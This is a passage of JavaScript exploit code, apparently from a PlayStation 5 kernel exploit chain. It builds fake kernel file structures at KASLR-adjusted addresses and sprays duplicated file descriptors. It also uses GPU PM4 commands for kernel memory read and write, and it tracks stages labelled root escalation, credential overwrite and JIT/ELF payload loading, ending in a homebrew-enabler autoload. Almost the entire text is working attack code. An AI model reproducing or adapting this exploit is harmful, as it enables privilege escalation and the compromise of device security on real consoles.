  q.p24pg = p24pg; q.tbBpg = tb.pg; q.tbOff = tb.s; q.tbFp = tb.fp; q.tbCount = tb.count;
  q.tbFromC2 = tb.region === 'c2';
  const kBase = tail.big;
  const k24 = BigInt.asUintN(64, kBase + BigInt(tailChunks) * 0x4000n);
  const realFp = BigInt(tb.fp);
  const kfakeA = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF));
  const kfakeB = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF2));
  const kfakeC = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF3));
  const kfakeD = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF4));
  const kfakeE = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF5));
  const kfakeF = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF6));
  const kfakeG = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF7));
  const kfakeH = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF8));
  const kfakeI = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF9));
  const kfakeJ = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF10));
  const kfakeK = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF11));
  const kfakeL = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF12));
  const kfakeM = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF13));
  const kfakeN = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF14));
  const kfakeO = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF15));
  const kfakeP = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF16));
  const kfakeQ = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF17));
  const kfakeR = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF18));
  const kfakeS = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF19));
  const kfakeT = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF20));
  const kfakeU = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF21));
  const kfakeV = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OFF22));
  const fakeOpsKVA = BigInt.asUintN(64, k24 + BigInt(P756_FAKE_OPS));
  q.fakeOps = fakeOpsKVA;
  const wrTarget = BigInt.asUintN(64, k24 + BigInt(P756_WRITE_OFF));
  const fdataA = BigInt.asUintN(64, wrTarget - 0x1cn);
  const fdataB = BigInt.asUintN(64, (realFp + 0x10n) - 0xbcn);
  const fdataC = BigInt.asUintN(64, (realFp + 0x14n) - 0xbcn);
  const fdataD = BigInt.asUintN(64, wrTarget - 0xbcn);
  const fdataE = BigInt.asUintN(64, wrTarget - 0xbcn);
  const fdataF = BigInt.asUintN(64, wrTarget - 0xbcn);
  const fdataG = BigInt.asUintN(64, wrTarget - 0xbcn);
  const wr32 = BigInt.asUintN(64, k24 + BigInt(P756_WRITE32_OFF));
  const fdataH = BigInt.asUintN(64, realFp + 0x10n);
  const fdataI = BigInt.asUintN(64, (realFp + 0x24n) - 0xbcn);
  const fdataJ = BigInt.asUintN(64, (realFp + 0x28n) - 0xbcn);
  const fdataK = BigInt.asUintN(64, wrTarget - 0xbcn);
  const fdataL = BigInt.asUintN(64, wrTarget - 0xbcn);
  const fdataM = BigInt.asUintN(64, wrTarget - 0xbcn);
  const fdataN = BigInt.asUintN(64, wrTarget - 0xbcn);
  const fdataO = BigInt.asUintN(64, wrTarget - 0xbcn);
  const fdataP = BigInt.asUintN(64, wrTarget - 0xbcn);
  const fdataQ = BigInt.asUintN(64, wrTarget - 0xbcn);
  const foChmodAddr = BigInt.asUintN(64, P756_SHMOPS + q.slide + 0x40n);
  const scratchAddr = BigInt.asUintN(64, k24 + BigInt(P756_SCRATCH_OFF));
  const fdataR = BigInt.asUintN(64, foChmodAddr - 0x14n);
  const fdataS = BigInt.asUintN(64, foChmodAddr - 0xbcn);
  const fdataT = BigInt.asUintN(64, (foChmodAddr + 4n) - 0xbcn);
  const fdataU = BigInt.asUintN(64, scratchAddr - 4n);
  const fdataV = BigInt.asUintN(64, scratchAddr - 0xbcn);
  q.newFoLow = Number((0x804753e8n + q.slide) & 0xffffffffn);
  q.wr32 = wr32;
  const fops = BigInt.asUintN(64, P756_SHMOPS + q.slide);
  q.fakeK = kfakeA; q.fakeK2 = kfakeB; q.wrTarget = wrTarget; q.origFp = realFp;
  q.expWrite = P756_WRITE_MODE & 0x1ff;
  q.kBase = kBase;
  q.expRead = Number(kBase & 0xffffffffn);
  q.readSafe = (q.slide > 0n && q.slideCount >= 2);
  q.twentyTwo = ((tb.s + 43 * 0x30 + 8) <= P756_SZ);
  const page24 = new Uint8Array(P756_SZ);
  page24.set(tail.page, 0);
  const DBG_S = BigInt.asUintN(64, 0xffffffff81c94064n + q.slide);
  q.dbgS = DBG_S;
  q.testVA = BigInt(P756_SRC + 0x3f00);
  const MASK_ADDR = BigInt.asUintN(64, 0xffffffff837c9e30n + q.slide);
  const HASH_ADDR = BigInt.asUintN(64, 0xffffffff837c9e38n + q.slide);
  const DMAP1_ADDR = BigInt.asUintN(64, 0xffffffff83d89294n + q.slide);
  const DMAP2_ADDR = BigInt.asUintN(64, 0xffffffff83d89298n + q.slide);
  const STATIC_RDS = [MASK_ADDR, MASK_ADDR + 4n, HASH_ADDR, HASH_ADDR + 4n, DMAP1_ADDR, DMAP2_ADDR, DBG_S, DBG_S + 4n, DBG_S + 8n, DBG_S + 0xcn, DBG_S + 0x24n, DBG_S + 0x28n, DBG_S + 0x88n, DBG_S + 0x8cn];
  const extOffs = [0x1900, 0x1a00, 0x1b00, 0x1c00, 0x1d00, 0x1e00, 0x2000, 0x2100, 0x2200, 0x2300, 0x2400, 0x2500, 0x2600, 0x2700, 0x2800, 0x2900, 0x2a00, 0x2b00, 0x2c00, 0x2d00, 0x2e00, 0x2f00];
  const extFds = STATIC_RDS.map((a) => BigInt.asUintN(64, a - 0xbcn)).concat([0n, 0n, 0n, 0n, 0n, 0n, 0n, 0n]);
  const offs = [P756_FAKE_OFF, P756_FAKE_OFF2, P756_FAKE_OFF3, P756_FAKE_OFF4, P756_FAKE_OFF5, P756_FAKE_OFF6, P756_FAKE_OFF7, P756_FAKE_OFF8, P756_FAKE_OFF9, P756_FAKE_OFF10, P756_FAKE_OFF11, P756_FAKE_OFF12, P756_FAKE_OFF13, P756_FAKE_OFF14, P756_FAKE_OFF15, P756_FAKE_OFF16, P756_FAKE_OFF17, P756_FAKE_OFF18, P756_FAKE_OFF19, P756_FAKE_OFF20, P756_FAKE_OFF21, P756_FAKE_OFF22].concat(extOffs);
  const fdsA = [fdataA, fdataB, fdataC, fdataD, fdataE, fdataF, fdataG, fdataH, fdataI, fdataJ, fdataK, fdataL, fdataM, fdataN, fdataO, fdataP, fdataQ, fdataR, fdataS, fdataT, fdataU, fdataV].concat(extFds);
  q.slotOffs = offs;
  for (let i = 0; i < offs.length; i++) {
    p756PutU64(page24, offs[i] + 0x00, fdsA[i]);
    p756PutU64(page24, offs[i] + 0x08, fops);
    p756PutU32(page24, offs[i] + 0x20, 0);
    p756PutU32(page24, offs[i] + 0x24, (P756_FAKE_FLAGS & ~0xff00) | ((i & 0xff) << 8));
    p756PutU32(page24, offs[i] + 0x28, P756_FAKE_REFCOUNT);
  }
  p756PutU64(page24, P756_FAKE_OFF16 + 0x08, fakeOpsKVA);
  p756PutU64(page24, P756_FAKE_OPS + 0x40, BigInt.asUintN(64, 0xffffffff804753e8n + q.slide));
  p756PutU32(page24, P756_WRITE_OFF - 8, 1);
  p756PutU32(page24, P756_WRITE_OFF - 4, 1);
  p756PutU32(page24, P756_WRITE_OFF, 0);
  p756PutU32(page24, P756_SCRATCH_OFF, 0);
  p756PutU32(page24, P756_SCRATCH_OFF + 4, 0);
  p756PutU32(page24, P756_SCRATCH_OFF + 0x18, 0);
  write_buffer(q.srcBuf, page24);
  const kfakes = [kfakeA, kfakeB, kfakeC, kfakeD, kfakeE, kfakeF, kfakeG, kfakeH, kfakeI, kfakeJ, kfakeK, kfakeL, kfakeM, kfakeN, kfakeO, kfakeP, kfakeQ, kfakeR, kfakeS, kfakeT, kfakeU, kfakeV].concat(extOffs.map((o) => BigInt.asUintN(64, k24 + BigInt(o))));
  q.kfakeVals = kfakes;
  q.pageBOrig = null;
  const p24Addr = (q.p24FromC2 ? P756_P2 : P756_P) + p24pg * P756_SZ;
  p756BuildWritePm4(q.pm4W24, P756_SRC, p24Addr);
  p756BuildWritePm4(q.pm4R, p24Addr, P756_DST + P756_VPLEN + p24pg * P756_SZ);
  q.exploitReady = true;
  q.leak = tail.desc;
  q.note = `tailTry=${idx + 1}/${q.tails.length}|kBase=0x${kBase.toString(16)}|k24=0x${k24.toString(16)}|kfakeA=0x${kfakeA.toString(16)}|kfakeB=0x${kfakeB.toString(16)}|realFp=0x${realFp.toString(16)}|fops=0x${fops.toString(16)}|slide=0x${q.slide.toString(16)}|readSafe=${q.readSafe ? 1 : 0}|twentyTwo=${q.twentyTwo ? 1 : 0}|base=${q.basePath}|tb=${tb.region || '?'}:p${tb.pg}:0x${tb.s.toString(16)}|tbFp=${tb.fp}|tbCnt=${tb.count}/${tb.total}|cands=${tb.cands.join('+')}`;
  return true;
}

function p756SetupExploit(q, c1, c2, tailChunks, expectedDups) {
  const start = q.firstDup, end = q.lastDup, cnt = end - start + 1;
  q.closeEnabled = (start > 0 && end >= start && cnt === expectedDups);
  q.cleanupCur = start; q.cleanupEnd = end;
  q.exploitReady = false;
  q.tailChunks = tailChunks;
  q.tailIdx = 0;
  const cand = [];
  for (const pair of [[c2, 'c2'], [c1, 'c1']]) {
    const scan = pair[0], region = pair[1];
    for (const t of scan.tails) {
      const page = new Uint8Array(P756_SZ);
      try { page.set(scan.b.subarray(t.pg * P756_SZ, (t.pg + 1) * P756_SZ), 0); } catch (e) {}
      cand.push({ region, pg: t.pg, val: t.val, big: t.big, zero: t.zero, o0: t.o0 || '0', tail16: t.tail16 || '0', strong: !!t.strong, page, desc: `${region}:p${t.pg}:0x${t.val}:z${t.zero}:t16=0x${t.tail16 || '0'}${t.strong ? ':S' : ':w'}` });
    }
  }
  cand.sort((a, b) => {
    const as = a.strong ? 1 : 0, bs = b.strong ? 1 : 0;
    if (as !== bs) return bs - as;
    if (a.zero !== b.zero) return b.zero - a.zero;
    const ar = a.region === 'c2' ? 0 : 1, br = b.region === 'c2' ? 0 : 1;
    if (ar !== br) return ar - br;
    return a.pg - b.pg;
  });
  const strictCand = cand.filter(c => c.strong);
  q.tails = strictCand;
  q.leakCand = cand.map(c => c.desc);
  q.leak = strictCand.length > 0 ? strictCand[0].desc : 'none';
  q.wantFake = p756FgetflExpected(P756_FAKE_FLAGS);
  q.slotWant = [];
  for (let i = 0; i < P756_RUNLEN; i++) q.slotWant.push(p756FgetflExpected((P756_FAKE_FLAGS & ~0xff00) | ((i & 0xff) << 8)) >>> 0);
  let basePath = 0;
  let targets = [];
  // Only use a cap16k base page from a donor that has strict tail candidates;
  // a mismatched donor base path can hang when tail comes from the other side.
  const PAY0 = 0x20007ffffffffffn, PAY1 = 0x4000000001fffffn;
  for (const pair of [[c2, 'c2'], [c1, 'c1']]) {
    const scan = pair[0], region = pair[1];
    // The active cap16k table can live on either donor, independent of which
    // donor supplied the retired-tail KVA pointer.
    for (const bp of scan.cap16k) {
      const sb = 8 + 14 * 0x30;
      const off = bp * P756_SZ + sb;
      const fp0 = p756U64(scan.b, off);
      if (fp0 > 0x1000n &&
          p756U64(scan.b, off + 8) === PAY0 &&
          p756U64(scan.b, off + 0x10) === PAY1) {
        targets.push({ region, pg: bp, s: sb, fp: fp0.toString(), count: 341, total: 341, cands: [14], base: true });
        basePath = 1;
        break;
      }
    }
  }
  const scanned = p756ScanTargets(c2, 'c2', q).concat(p756ScanTargets(c1, 'c1', q));
  for (const tc of scanned) {
    let dupPg = false;
    for (const have of targets) if (have.region === tc.region && have.pg === tc.pg) { dupPg = true; break; }
    if (!dupPg) targets.push(tc);
  }
  targets.sort((a, b) => {
    const ab = a.base ? 1 : 0, bb = b.base ? 1 : 0;
    if (ab !== bb) return bb - ab;
    return b.count - a.count;
  });
  q.targets = targets.slice(0, P756_MAX_TARGETS);
  const candSet = new Set();
  for (const tg of q.targets) for (const fd of tg.cands) candSet.add(fd);
  const candSorted = Array.from(candSet).sort((a, b) => a - b);
  q.candFds = candSorted.length > P756_MAX_CAND_FDS ? candSorted.slice(0, P756_MAX_CAND_FDS) : candSorted;
  q.injOk = 0; q.injLastErr = 0;
  q.basePath = basePath;
  q.mntPath = p756Str(P756_MNT_PATH); q.fstypePath = p756Str('devfs');
  q.fstypeKey = p756Str('fstype'); q.fspathKey = p756Str('fspath');
  q.iov = p756M(0x40);
  write64(q.iov + 0, BigInt(q.fstypeKey)); write64(q.iov + 8, 7n);
  write64(q.iov + 16, BigInt(q.fstypePath)); write64(q.iov + 24, 6n);
  write64(q.iov + 32, BigInt(q.fspathKey)); write64(q.iov + 40, 7n);
  write64(q.iov + 48, BigInt(q.mntPath)); write64(q.iov + 56, BigInt(P756_MNT_PATH.length + 1));
  q.mp4Path = p756Str(P756_MP4_PATH); q.devstatPath = p756Str(P756_DEVSTAT_PATH); q.dmemcntPath = p756Str(P756_DMEMCNT_PATH); q.decidPath = p756Str(P756_DECID_PATH); q.mp4decidPath = p756Str(P756_MP4DECID_PATH);
  const tb = q.targets.length > 0 ? q.targets[0] : null;
  if (strictCand.length > 0 && tb) {
    p756ApplyTail(q, 0, tailChunks);
    q.note = `${q.note}|strict=${strictCand.length}/${cand.length}`;
  } else {
    q.note = `no-tail-or-tb strict=${strictCand.length}/${cand.length} tails=${c1.tails.length}|c2=${c2.tails.length} tb=${tb ? 1 : 0} base=${basePath}`;
    q.exploitReady = false;
  }
  return q.note;
}

function p756EmitFinal(q, err) {
  p756Sync('P756$', `leak=${q.leak}|slide=0x${q.slide.toString(16)}|ready=${q.exploitReady ? 1 : 0}|hit=${q.hitFd}|rootOk=${q.rootOk ? 1 : 0}|pid=${q.pid}|dmap=0x${q.dmapBase.toString(16)}|alias=0x${q.dmapAlias.toString(16)}|pageOk=${q.pageOk ? 1 : 0}|aliasOk=${q.aliasOk ? 1 : 0}|verifyOk=${q.verifyOk ? 1 : 0}|rootFinal=${q.dbgRootFinal ? 1 : 0}|cleanup=${q.cleanupCur}|rangeEnd=${q.cleanupEnd}|testOk=${q.testOk ? 1 : 0}|copyOk=${q.pageCopyOk ? 1 : 0}|gpuDirect=${q.gpuDirectOk ? 1 : 0}|liveCred=0x${q.liveCred.toString(16)}|jitBits=${q.jitBitsOk ? 1 : 0}|jxOk=${q.jxOk ? 1 : 0}|elfOk=${q.elfOk ? 1 : 0}|elfSrc=${q.elfSrc}|elfErr=${q.elfErr}|elfLoads=${q.elfLoads}|elfRela=${q.elfRela}|elfSym=${q.elfSym}|elfUnres=${q.elfUnresolved}|chunksOk=${q.jxChunksOk}|imageOk=${q.jxImageOk ? 1 : 0}|rxWr=${q.rxWr}|bssEndOk=${q.bssEndOk ? 1 : 0}|stubOk=${q.stubOk ? 1 : 0}|dlOk=${q.dlOk ? 1 : 0}|dlOut=0x${q.dlOut.toString(16)}|entryOut=${q.entryOut}|entryOk=${q.jxEntryOk ? 1 : 0}|kpM=${q.kpMaster}|kpV=${q.kpVictim}|kpP=${q.kpPipe0},${q.kpPipe1}|kpipe=0x${q.kpPipeFile.toString(16)}|kdata=0x${q.kpKdata.toString(16)}|jxOff=0x${q.jxOff.toString(16)}|res=${q.resMode}|resOk=${q.resOk ? 1 : 0}|resCnt=${q.resCount}|jxRet=0x${q.jxRet.toString(16)}|jxRetOk=${q.jxRetOk ? 1 : 0}|jxPidOk=${q.jxPidOk ? 1 : 0}|jxNotifyOk=${q.jxNotifyOk ? 1 : 0}|jxSumOk=${q.jxSumOk ? 1 : 0}|jxRelocOk=${q.jxRelocOk ? 1 : 0}|jxMallocOk=${q.jxMallocOk ? 1 : 0}|jxStrlenOk=${q.jxStrlenOk ? 1 : 0}|jxMem=0x${q.jxMem.toString(16)}|phase=${q.phase}|err=${err}`);
  const okAll = !!(q.exploitReady && q.verifyOk && q.dbgRootFinal && q.jxOk);
  globalThis.PS5_PROBE_SUCCESS = okAll;
  globalThis.PS5_PROBE_KIND = 'P756';
  if (okAll) globalThis.PS5_PROBE_MESSAGE = '';
  else if (!q.exploitReady) globalThis.PS5_PROBE_MESSAGE = (q.stop && q.lastDup < 0) ? 'probe setup failed (early stage / GPU submit)' : ((q.tails && q.tails.length) ? 'tail candidate invalid' : 'tail page missed');
  else if (q.hitFd < 0) globalThis.PS5_PROBE_MESSAGE = 'tail hit but fd-table target missed';
  else if (!q.verifyOk) globalThis.PS5_PROBE_MESSAGE = 'verified fd but write check failed';
  else if (!q.dbgRootFinal) globalThis.PS5_PROBE_MESSAGE = 'root escalation did not finish';
  else if (!q.jxOk) globalThis.PS5_PROBE_MESSAGE = 'JIT/ELF stage failed';
  else globalThis.PS5_PROBE_MESSAGE = 'probe incomplete';
  if (okAll && globalThis.INKJET_UI !== true && globalThis.HEN_AUTO_LOAD !== false) {
    try { p756HenAutoload(); } catch (e) {}
  }
  return okAll;
}

function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const q = p756;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const rv = (tag) => num(v[q.ridx[tag]]);
  if (R === 0) {
    const drainActive = Object.values(P756_EXP.drainWrites || {}).reduce((a, b) => a + b, 0) > 0;
    q.gcFd = rv('open_gc'); q.shmFd = rv('shm'); q.xferFd = rv('xfer'); q.shm2Fd = rv('shm2');
    q.drainFd = drainActive ? rv('drain_shm') : -1; q.drain2Fd = drainActive ? rv('drain_shm2') : -1;
    q.zeroFd = rv('open_zero'); q.rtmFd = rv('rtm_socket');
    try {
      const b = read_memory(q.sv, 8, 'P756SV');
      q.sv0 = p756U32(b, 0); q.sv1 = p756U32(b, 4);
    } catch (e) {}
    const err = p756ReadErrno(v, q);
    try { q.pid = Number(BigInt.asIntN(64, v[0])); } catch (e) { q.pid = -1; }
    p756Sync('P756A', `pid=${q.pid}|gc=${q.gcFd}|shm=${q.shmFd}|xfer=${q.xferFd}|shm2=${q.shm2Fd}|drain=${q.drainFd}/${q.drain2Fd}|sv=${q.sv0},${q.sv1}|zero=${q.zeroFd}|rtmFd=${q.rtmFd}|err=${err}`);
    if (q.gcFd < 0 || q.shmFd < 0 || q.xferFd < 0 || q.shm2Fd < 0 || (drainActive && (q.drainFd < 0 || q.drain2Fd < 0)) || q.zeroFd < 0 || q.sv0 < 0 || q.sv1 < 0 || q.rtmFd < 0) q.stop = true;
    return false;
  }
  if (R === 1) {
    if (q.stop) { p756Sync('P756B', 'stopped'); return false; }
    let rtmInfo = 'none';
    try {
      const rec = rv('rtm_recv');
      if (rec >= 8) {
        const rb = read_buffer(q.reply, Math.min(rec, 0x400));
        const sl = p756FindSlide(rb, rec);
        q.slide = sl.slide; q.slideCount = sl.count;
        rtmInfo = `rec=${rec}|slide=0x${sl.slide.toString(16)}|sc=${sl.count}|sig=${sl.samples.join(',')}`;
      } else rtmInfo = `rec=${rec}`;
    } catch (e) { rtmInfo = 'err'; }
    p756Sync('P756S', rtmInfo);
    const mmP = rv('mmapP'), mmD = rv('mmapDST'), mmC = rv('mmapCMD'), mmS = rv('mmapSRC');
    const zD = rv('zeroDST'), zC = rv('zeroCMD'), zS = rv('zeroSRC'), ml = rv('mlockP');
    const wAll = rv('wAll');
    const wc = (() => { let t = 0, ok = true; let idx = 0; for (let off = 0; off < P756_PAGES * 0x1c; off += P756_SOCK_CHUNK, idx++) { const len = Math.min(P756_SOCK_CHUNK, P756_PAGES * 0x1c - off); const v = rv('cmdR2w' + idx); if (v !== len) ok = false; t += v > 0 ? v : 0; } return ok ? t : -1; })();
    const rc = (() => { let t = 0, ok = true; let idx = 0; for (let off = 0; off < P756_PAGES * 0x1c; off += P756_SOCK_CHUNK, idx++) { const len = Math.min(P756_SOCK_CHUNK, P756_PAGES * 0x1c - off); const v = rv('cmdR2r' + idx); if (v !== len) ok = false; t += v > 0 ? v : 0; } return ok ? t : -1; })();
    const sub = rv('submitR2'), sl = rv('sleepR2');
    q.firstDup = rv('dupFirst');
    let ctl = 0, patN = 0;
    const basePatQwords = P756_PAGES * (P756_SZ / 8);
    try { const c = p756Scan(P756_DST, P756_PAGES); patN = c.pat; ctl = (c.pat === basePatQwords) ? 1 : 0; } catch (e) {}
    const err = p756ReadErrno(v, q);
    p756Sync('P756B', `mmP=0x${(mmP >>> 0).toString(16)}|mmD=0x${(mmD >>> 0).toString(16)}|mmC=0x${(mmC >>> 0).toString(16)}|mmS=0x${(mmS >>> 0).toString(16)}|zero=${zD},${zC},${zS}|ml=${ml}|wAll=${wAll}|wc=${wc}|rc=${rc}|sub=${sub}|slp=${sl}|pat=${patN}|ctl=${ctl}|firstDup=${q.firstDup}|err=${err}`);
    if (mmP !== P756_P || mmD !== P756_DST || mmC !== P756_CMD || mmS !== P756_SRC || zD !== P756_DST_LEN || zC !== P756_CMD_LEN || zS !== P756_SZ || ml !== 0 || wAll !== P756_PAGES * P756_SZ || wc !== P756_PAGES * 0x1c || rc !== P756_PAGES * 0x1c || sub !== 0 || sl !== 0 || !ctl || q.firstDup < 0) q.stop = true;
    if (!q.stop) p756BuildReadPm4(q.pm4, P756_P, P756_DST + P756_VPLEN);
    return false;
  }
  if (R >= 2 && R <= 7) {
    if (R === 2) {
      const mmP2 = rv('mmapP2'), ml2 = rv('mlockP2'), wAll2 = rv('wAll2'), err = p756ReadErrno(v, q);
      p756Sync('P756C', `mmapP2=0x${(mmP2 >>> 0).toString(16)}|mlockP2=${ml2}|wAll2=${wAll2}|err=${err}`);
      if (mmP2 !== P756_P2 || ml2 !== 0 || wAll2 !== P756_PAGES * P756_SZ) q.stop = true;
    }
    return false;
  }
  if (R === 8) {
    if (q.stop) { p756Sync('P756D', 'stopped'); return false; }
    q.preEndFd = rv('dupPreEnd');
    const err = p756ReadErrno(v, q);
    p756Sync('P756D', `preEndFd=${q.preEndFd}|err=${err}`);
    return false;
  }
  if (R === 9) {
    if (q.stop) { p756Sync('P756D2', 'stopped'); return false; }
    const pdc = rv('mprotectCOW'), pdg = rv('mprotectGPUW'), tr0 = rv('trunc0');
    const pdc2 = rv('mprotectCOW2'), pdg2 = rv('mprotectGPUW2'), tr2b = rv('trunc2');
    const err = p756ReadErrno(v, q);
    p756Sync('P756D2', `mpc=${pdc}|mpg=${pdg}|tr0=${tr0}|mpc2=${pdc2}|mpg2=${pdg2}|tr2=${tr2b}|reorder=${P756_EXP.reorderR9 ? 1 : 0}|free=${P756_EXP.freeP2First ? 'p2first' : 'pfirst'}|drain=${P756_EXP.drainBytes}|drainW=${Object.values(P756_EXP.drainWrites || {}).reduce((a, b) => a + b, 0)}|split=${P756_EXP.splitFree ? 1 : 0}|d9a=${q.d9aCount || 0}|expDups=${q.expectedDups || 0}|err=${err}`);
    return false;
  }
  if (R >= 10 && R <= 14) return false;
  if (R === 15) {
    if (q.stop) { p756Sync('P756E', 'stopped'); return false; }
    q.lastDup = rv('dupEnd');
    const c1 = p756Scan(P756_DST + P756_VPLEN, P756_PAGES);
    const c2 = p756Scan(P756_DST, P756_PAGES);
    const start = q.firstDup;
    const end = q.lastDup;
    const cnt = end - start + 1;
    const expectedDups = q.expectedDups || P756_TOTAL_DUPS;
    q.closeEnabled = (start > 0 && end >= start && cnt === expectedDups);
    q.cleanupCur = start; q.cleanupEnd = end;
    const err = p756ReadErrno(v, q);
    const mpc2 = P756_EXP.splitFree ? rv('mprotectCOW2R15') : -3;
    const mpg2 = P756_EXP.splitFree ? rv('mprotectGPUW2R15') : -3;
    const tr2 = P756_EXP.splitFree ? rv('trunc2R15') : rv('trunc2');
    const note = p756SetupExploit(q, c1, c2, 24, expectedDups);
    q.growStart = 0; q.scan2R = 0;
    if (!q.exploitReady) {
      if (P756_EXP.retryBOnTailFail && !P756_EXP.skipNoTailGrow) {
        q.growStart = 16; q.scan2R = 16 + P756_GROW_ROUNDS; q.growAdded = P756_RETRY_ADD_DUPS; q.didGrowRetry = true;
        q.injStart = 16; q.injN = 0; q.probeR = 990; q.credR = 991; q.rootR = 992; q.staticR = 993; q.postStart = 994;
      } else {
        q.growStart = 0; q.scan2R = 0;
        q.injStart = 16; q.injN = 0; q.probeR = 16; q.credR = 17; q.rootR = 18; q.staticR = 19; q.postStart = 20;
      }
    } else {
      q.injStart = 16; q.injN = q.targets.length;
      q.probeR = q.injStart + q.injN;
      q.credR = q.probeR + 1; q.rootR = q.probeR + 2; q.staticR = q.probeR + 3; q.postStart = q.probeR + 4;
    }
    const tlist = q.targets.map(t => `${t.region}:p${t.pg}:0x${t.s.toString(16)}`).join(';');
    p756Sync('P756E', `firstDup=${start}|lastDup=${end}|range=${start}..${end}:${cnt}:${q.closeEnabled ? 1 : 0}|mpc2=${mpc2}|mpg2=${mpg2}|tr2=${tr2}|c1cap8k=${c1.cap8k.join(',')}|c1cap16k=${c1.cap16k.join(',')}|c1tails=${c1.tails.map(t => `p${t.pg}:0x${t.val}:z${t.zero}`).join(';')}|c1pages=${c1.pages}|c2cap8k=${c2.cap8k.join(',')}|c2cap16k=${c2.cap16k.join(',')}|c2tails=${c2.tails.map(t => `p${t.pg}:0x${t.val}:z${t.zero}`).join(';')}|c2pages=${c2.pages}|c1ptrs=${c1.ptrs.join(',')}|c2ptrs=${c2.ptrs.join(',')}|c1near=${c1.near.join(';')}|c2near=${c2.near.join(';')}|tcount=${q.targets.length}|cands=${q.candFds.length}|tlist=${tlist}|tails=${q.leakCand.join(';')}|tailIdx=${q.tailIdx}|note=${note}|err=${err}`);
    return false;
  }
  if (q.scan2R > 0 && R === q.scan2R) {
    if (q.stop) { p756Sync('P756T', 'stopped'); return false; }
    const c1 = p756Scan(P756_DST + P756_VPLEN, P756_PAGES);
    const c2 = p756Scan(P756_DST, P756_PAGES);
    q.lastDup = q.lastDup + q.growAdded;
    const err = p756ReadErrno(v, q);
    const start = q.firstDup, end = q.lastDup, cnt = end - start + 1;
    const expectedDups = (q.expectedDups || P756_TOTAL_DUPS) + q.growAdded;
    const note = p756SetupExploit(q, c1, c2, 48, expectedDups);
    q.growStart = 0; q.scan2R = 0; q.injStart = R + 1;
    q.injN = q.exploitReady ? q.targets.length : 0;
    q.probeR = q.injStart + q.injN;
    q.credR = q.probeR + 1; q.rootR = q.probeR + 2; q.staticR = q.probeR + 3; q.postStart = q.probeR + 4;
    const tlist = q.targets.map(t => `${t.region}:p${t.pg}:0x${t.s.toString(16)}`).join(';');
    p756Sync('P756T', `mode=retryB|range=${start}..${end}:${cnt}|c1cap8k=${c1.cap8k.join(',')}|c1cap16k=${c1.cap16k.join(',')}|c1tails=${c1.tails.map(t => `p${t.pg}:0x${t.val}:z${t.zero}`).join(';')}|c2cap8k=${c2.cap8k.join(',')}|c2cap16k=${c2.cap16k.join(',')}|c2tails=${c2.tails.map(t => `p${t.pg}:0x${t.val}:z${t.zero}`).join(';')}|c1near=${c1.near.join(';')}|c2near=${c2.near.join(';')}|tcount=${q.targets.length}|cands=${q.candFds.length}|tlist=${tlist}|tails=${q.leakCand.join(';')}|tailIdx=${q.tailIdx}|note=${note}|err=${err}`);
    return false;
  }
  if (R >= q.injStart && R < q.injStart + q.injN) {
    const err = p756ReadErrno(v, q);
    const ok = (rv('injSeek') === 0 && rv('injW') === P756_SZ && rv('injSeek2') === 0 && rv('injR') === P756_SZ && rv('injCmdW') === 0x1c && rv('injCmdR') === 0x1c && rv('injSubmit') === 0 && rv('injSleep') === 0);
    if (ok) q.injOk++;
    q.injLastErr = err;
    return false;
  }
  if (R === q.probeR) {
    const err = p756ReadErrno(v, q);
    const wc = rv('writeCmdWA'), rc = rv('readCmdWA'), sa = rv('submitWA'), sla = rv('sleepWA');
    const wcb = -2, rcb = -2, sb = -2, slb = -2;
    const vals = []; let hit = -1; let hitSlot = -1;
    for (let i = 0; i < q.candFds.length; i++) {
      const val = rv('gf' + i);
      vals.push(q.candFds[i] + ':' + val);
      if (hit < 0) {
        const si = q.slotWant.indexOf(val >>> 0);
        if (si >= 0) {
          const h = q.candFds[i] - si;
          if (h >= q.firstDup && h + (P756_RUNLEN - 1) <= q.lastDup) { hitSlot = si; hit = h; }
        }
      }
    }
    q.hitFd = hit; q.hitSlot = hitSlot;
    if (hit >= 0 && q.tails && q.tails[q.tailIdx]) q.leak = q.tails[q.tailIdx].desc;
    const tryNo = (q.tails && q.tails.length) ? (q.tailIdx + 1) : 0;
    const tryTotal = (q.tails && q.tails.length) ? q.tails.length : 0;
    let dbgFake = '';
    if (P756_EXP.debugFakeReadback && q.exploitReady) {
      try {
        const db = read_memory(P756_DST + P756_VPLEN + q.p24pg * P756_SZ + 0x120, 16, 'P756DBGF');
        dbgFake = `|dbg0=0x${p756U32(db, 0).toString(16)},0x${p756U32(db, 4).toString(16)},0x${p756U32(db, 8).toString(16)},0x${p756U32(db, 12).toString(16)}`;
      } catch (e) { dbgFake = '|dbg0=err'; }
    }
